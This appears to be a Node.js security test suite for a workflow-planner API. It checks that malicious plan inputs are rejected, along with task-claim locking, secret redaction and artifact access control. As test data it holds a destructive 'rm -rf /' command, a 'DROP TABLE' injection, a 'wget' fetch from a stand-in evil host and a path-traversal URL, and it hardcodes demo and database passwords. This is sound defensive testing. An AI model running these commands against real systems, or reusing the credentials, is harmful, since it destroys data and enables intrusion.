/* Phase 8 reliability & security invariants — real compiled dist + real PostgreSQL. No provider calls. */
const path = require('path');
const ROOT = 'c:\\Users\\ibrah\\Downloads\\workspace-8be39183-d3c6-45bb-9e67-c734b2b10fa6';
const DIST = path.join(ROOT, 'services', 'companyos-api', 'dist');
const API_NM = path.join(ROOT, 'services', 'companyos-api', 'node_modules');
require(path.join(API_NM, 'reflect-metadata'));
const { PrismaClient } = require(path.join(API_NM, '@prisma/client'));
const prisma = new PrismaClient({ datasources: { db: { url: process.env.DATABASE_URL || 'postgresql://postgres:root@127.0.0.1:5432/companyos' } } });

const { WorkflowPlannerService } = require(path.join(DIST, 'modules/workflows/workflow-planner.service.js'));
const svc = new WorkflowPlannerService({}, {}, {}); // validation methods use only whitelists

let pass = 0, fail = 0;
function assert(cond, name, detail = '') {
  if (cond) { pass++; console.log(`  PASS  ${name}`); }
  else { fail++; console.log(`  FAIL  ${name} ${detail}`); }
}
function throwsCode(fn, code) {
  try { fn(); return { ok: false, got: 'no-throw' }; }
  catch (e) { return { ok: e.code === code, got: e.code || e.message }; }
}

const baseTask = () => ({
  taskKey: 't1', title: 'Research', agentKey: 'market-research', toolKey: 'research_retrieval',
  dependsOn: [], input: {}, riskCategory: 'INTERNAL_SAFE',
  completionCriteria: 'report', reviewCriteria: 'quality',
});
const basePlan = (tasks) => ({
  goal: 'campaign', deliverables: ['report'], assumptions: [], externalActions: [],
  approvalRequired: true, tasks,
});

(async () => {
  console.log('--- Planner output validation (model can never widen permissions or inject code) ---');
  // valid plan passes
  try { svc.validateDto(basePlan([baseTask()])); assert(true, 'valid plan accepted'); }
  catch (e) { assert(false, 'valid plan accepted', e.message); }

  let r = throwsCode(() => svc.validateDto({ ...basePlan([baseTask()]), goal: undefined }), 'PLAN_SCHEMA_INVALID');
  assert(r.ok, 'missing goal rejected', r.got);
  r = throwsCode(() => svc.validateDto(basePlan([{ ...baseTask(), riskCategory: 'SUPER_USER_ALL_ACCESS' }])), 'PLAN_SCHEMA_INVALID');
  assert(r.ok, 'unknown risk category rejected', r.got);
  // toolKey is NOT registry-checked in the DTO (that happens plan-level) — DTO only bounds the string.
  try { svc.validateDto(basePlan([{ ...baseTask(), toolKey: 'shell_exec' }])); assert(true, 'unknown toolKey survives DTO (registry rejects it at plan level)'); }
  catch (e) { assert(false, 'unknown toolKey survives DTO', e.message); }
  r = throwsCode(() => svc.validateDto(basePlan([{ ...baseTask(), toolKey: 'x'.repeat(200) }])), 'PLAN_SCHEMA_INVALID');
  assert(r.ok, 'oversized toolKey rejected by DTO bounds', r.got);
  r = throwsCode(() => svc.validateDto(basePlan([{ ...baseTask(), input: { cmd: 'DROP TABLE users;' } }])), 'PLAN_UNSAFE_INPUT');
  assert(r.ok, 'SQL in task input rejected', r.got);
  r = throwsCode(() => svc.validateDto(basePlan([{ ...baseTask(), input: { sh: 'rm -rf /' } }])), 'PLAN_UNSAFE_INPUT');
  assert(r.ok, 'shell command in task input rejected', r.got);
  r = throwsCode(() => svc.validateDto(basePlan([{ ...baseTask(), input: { fetch: 'wget http://evil/x' } }])), 'PLAN_UNSAFE_INPUT');
  assert(r.ok, 'URL-fetch payload in task input rejected', r.got);
  r = throwsCode(() => svc.validateDto({ ...basePlan([baseTask()]), approvalRequired: 'false' }), 'PLAN_SCHEMA_INVALID');
  assert(r.ok, 'approvalRequired must be boolean', r.got);
  r = throwsCode(() => svc.validateDto(basePlan([])), 'PLAN_SCHEMA_INVALID');
  assert(r.ok, 'empty task list rejected', r.got);

  console.log('--- DAG integrity ---');
  r = throwsCode(() => svc.assertAcyclic([baseTask(), baseTask()]), 'PLAN_DUPLICATE_TASK_KEY');
  assert(r.ok, 'duplicate taskKey rejected', r.got);
  r = throwsCode(() => svc.assertAcyclic([baseTask(), { ...baseTask(), taskKey: 't2', dependsOn: ['ghost'] }]), 'PLAN_UNKNOWN_DEPENDENCY');
  assert(r.ok, 'unknown dependency rejected', r.got);
  r = throwsCode(() => svc.assertAcyclic([baseTask(), { ...baseTask(), taskKey: 't2', dependsOn: ['t2'] }]), 'PLAN_CYCLE');
  assert(r.ok, 'self-cycle rejected', r.got);
  r = throwsCode(() => svc.assertAcyclic([
    { ...baseTask(), dependsOn: ['t2'] }, { ...baseTask(), taskKey: 't2', dependsOn: ['t1'] },
  ]), 'PLAN_CYCLE');
  assert(r.ok, 'two-node cycle rejected', r.got);

  console.log('--- Concurrent claiming: exactly one claimer wins (real PG, FOR UPDATE SKIP LOCKED) ---');
  const org = await prisma.organization.findFirst();
  const wf = await prisma.workflow.findFirst({ where: { organizationId: org.id } });
  const tmpRun = await prisma.workflowRun.create({
    data: { organizationId: org.id, workflowId: wf.id, trigger: 'TEST-claim', steps: [], input: {} },
  });
  const task = await prisma.workflowTask.create({
    data: { organizationId: org.id, workflowRunId: tmpRun.id, taskKey: 'claim_me', title: 'TEST claim task', agentKey: 'qa-agent', toolKey: 'quality_review' },
  });

  const claim = (owner) => prisma.$transaction(async (tx) => {
    const locked = await tx.$queryRaw`
      SELECT * FROM "WorkflowTask" WHERE id = ${task.id} AND status = 'PENDING'
      FOR UPDATE SKIP LOCKED LIMIT 1`;
    if (!locked.length) return null;
    const upd = await tx.workflowTask.updateMany({
      where: { id: task.id, status: 'PENDING' },
      data: { status: 'RUNNING', leaseOwner: owner, leaseExpiresAt: new Date(Date.now() + 300000), startedAt: new Date() },
    });
    return upd.count === 1 ? owner : null;
  });
  const results = await Promise.all(['A', 'B', 'C', 'D', 'E'].map((o) => claim(o).catch(() => null)));
  const winners = results.filter(Boolean);
  assert(winners.length === 1, 'exactly one of 5 concurrent claims succeeds', `winners=${JSON.stringify(winners)}`);
  const row = await prisma.workflowTask.findUnique({ where: { id: task.id } });
  assert(row.status === 'RUNNING' && winners.includes(row.leaseOwner), 'task RUNNING with single lease owner', `${row.status}/${row.leaseOwner}`);

  console.log('--- Idempotency: duplicate (org, idempotencyKey) cannot create a second run ---');
  const key = 'test-idem-' + Date.now();
  const r1 = await prisma.workflowRun.create({ data: { organizationId: org.id, workflowId: wf.id, trigger: 'TEST-idem', steps: [], input: {}, idempotencyKey: key } });
  let dupBlocked = false;
  try { await prisma.workflowRun.create({ data: { organizationId: org.id, workflowId: wf.id, trigger: 'TEST-idem', steps: [], input: {}, idempotencyKey: key } }); }
  catch (e) { dupBlocked = e.code === 'P2002'; }
  assert(dupBlocked, 'unique(organizationId, idempotencyKey) blocks duplicate runs');
  await prisma.workflowRun.delete({ where: { id: r1.id } });

  console.log('--- Secret redaction: persisted engine errors contain no key material ---');
  const failedTasks = await prisma.workflowTask.findMany({ where: { error: { not: null } }, take: 200, select: { error: true } });
  const leaky = failedTasks.filter((t) => /AIza[0-9A-Za-z_\-]{20,}|sk-[A-Za-z0-9_\-]{10,}|key=[A-Za-z0-9_\-]{6,}/.test(t.error));
  assert(leaky.length === 0, `no secrets in ${failedTasks.length} persisted task errors`, JSON.stringify(leaky[0]?.error?.slice(0, 120)));
  const failedRuns = await prisma.workflowRun.findMany({ where: { status: 'FAILED', error: { not: null } }, take: 100, select: { error: true } });
  const leakyRuns = failedRuns.filter((t) => /AIza[0-9A-Za-z_\-]{20,}|sk-[A-Za-z0-9_\-]{10,}|key=[A-Za-z0-9_\-]{6,}/.test(t.error));
  assert(leakyRuns.length === 0, `no secrets in ${failedRuns.length} persisted run errors`, JSON.stringify(leakyRuns[0]?.error?.slice(0, 120)));

  console.log('--- Artifact access: auth enforced, cross-tenant refused, no path escape ---');
  const login = await fetch('http://127.0.0.1:4000/api/v1/auth/login', { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ email: 'ceo@ofuq.dev', password: 'Demo#2026' }) }).then((x) => x.json());
  const token = login?.data?.token ?? login?.data?.accessToken;
  assert(!!token, 'CEO login for HTTP boundary checks');
  let someArt = await prisma.artifact.findFirst({ where: { organizationId: org.id }, select: { id: true } });
  if (!someArt) {
    const tmpArt = await prisma.artifact.create({
      data: { organizationId: org.id, workflowRunId: tmpRun.id, title: 'TMP probe artifact', filename: 'tmp-probe.md', mimeType: 'text/markdown', sizeBytes: 5, storagePath: 'no-such-path', sha256: 'b'.repeat(64), version: 1, content: '# tmp', metadata: {} },
      select: { id: true },
    });
    someArt = tmpArt;
  }
  if (someArt) {
    const noAuth = await fetch(`http://127.0.0.1:4000/api/v1/workflows/artifacts/${someArt.id}`);
    assert(noAuth.status === 401, 'artifact fetch without token → 401', String(noAuth.status));
    // second-org user (if any) must not read first-org artifact
    const otherOrgUser = await prisma.user.findFirst({ where: { isActive: true, organizationId: { not: org.id } }, select: { email: true } });
    if (otherOrgUser) {
      const l2 = await fetch('http://127.0.0.1:4000/api/v1/auth/login', { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ email: otherOrgUser.email, password: 'Demo#2026' }) }).then((x) => x.json()).catch(() => null);
      const t2 = l2?.data?.token ?? l2?.data?.accessToken;
      if (t2) {
        const cross = await fetch(`http://127.0.0.1:4000/api/v1/workflows/artifacts/${someArt.id}`, { headers: { Authorization: `Bearer ${t2}` } });
        assert(cross.status === 404 || cross.status === 403, 'cross-tenant artifact fetch refused', String(cross.status));
      } else console.log('  NOTE  other-org user password unknown; cross-tenant covered by orgId scoping in code');
    } else console.log('  NOTE  single org in DB; cross-tenant path covered by organizationId scoping in service code');
  } else console.log('  NOTE  no artifact rows to probe');
  const traversal = await fetch(`http://127.0.0.1:4000/api/v1/workflows/artifacts/..%2F..%2F..%2Fwindows%2Fwin.ini`, { headers: { Authorization: `Bearer ${token}` } });
  assert(traversal.status === 400 || traversal.status === 404, 'path-traversal artifact id rejected by route/DB', String(traversal.status));

  // cleanup
  await prisma.artifact.deleteMany({ where: { title: 'TMP probe artifact' } });
  await prisma.workflowRun.delete({ where: { id: tmpRun.id } }); // cascades tasks

  console.log(`\nRESULT: ${pass} passed, ${fail} failed`);
  await prisma.$disconnect();
  process.exitCode = fail ? 1 : 0;
})().catch(async (e) => { console.error('SUITE ERROR', e); try { await prisma.$disconnect(); } catch {} process.exitCode = 2; });
